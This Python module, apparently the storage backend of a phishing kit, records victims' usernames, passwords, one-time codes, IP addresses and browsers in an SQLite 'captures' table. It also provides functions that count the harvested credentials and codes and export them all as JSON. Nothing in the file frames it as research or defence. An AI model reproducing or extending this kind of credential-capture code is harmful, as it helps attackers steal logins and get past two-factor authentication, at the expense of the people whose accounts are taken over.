# core/storage.py
import sqlite3, datetime, json, os
from config import CONFIG

DB = CONFIG["db_file"]
os.makedirs(os.path.dirname(DB), exist_ok=True)

SCHEMA = """
CREATE TABLE IF NOT EXISTS captures (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    ts TEXT NOT NULL,
    stage TEXT NOT NULL,
    username TEXT,
    identifier TEXT,
    password TEXT,
    otp TEXT,
    ip TEXT,
    ua TEXT
);
"""

def _conn():
    c = sqlite3.connect(DB)
    c.row_factory = sqlite3.Row
    c.execute(SCHEMA)
    return c

def save(stage: str, **kw):
    with _conn() as c:
        c.execute(
            "INSERT INTO captures(ts,stage,username,identifier,password,otp,ip,ua) "
            "VALUES(?,?,?,?,?,?,?,?)",
            (datetime.datetime.utcnow().isoformat() + "Z",
             stage,
             kw.get("username"),
             kw.get("identifier"),
             kw.get("password"),
             kw.get("otp"),
             kw.get("ip"),
             kw.get("ua"),
             )
        )
        c.commit()

def all_captures() -> list[dict]:
    with _conn() as c:
        rows = c.execute("SELECT * FROM captures ORDER BY id DESC").fetchall()
    return [dict(r) for r in rows]

def stats() -> dict:
    with _conn() as c:
        total = c.execute("SELECT COUNT(*) FROM captures").fetchone()[0]
        creds = c.execute("SELECT COUNT(*) FROM captures WHERE stage='credentials'").fetchone()[0]
        otps  = c.execute("SELECT COUNT(*) FROM captures WHERE stage='otp'").fetchone()[0]
        users = c.execute("SELECT COUNT(DISTINCT username) FROM captures").fetchone()[0]
    return {"total": total, "credentials": creds, "otps": otps, "users": users}

def export_json() -> str:
    return json.dumps(all_captures(), indent=2)
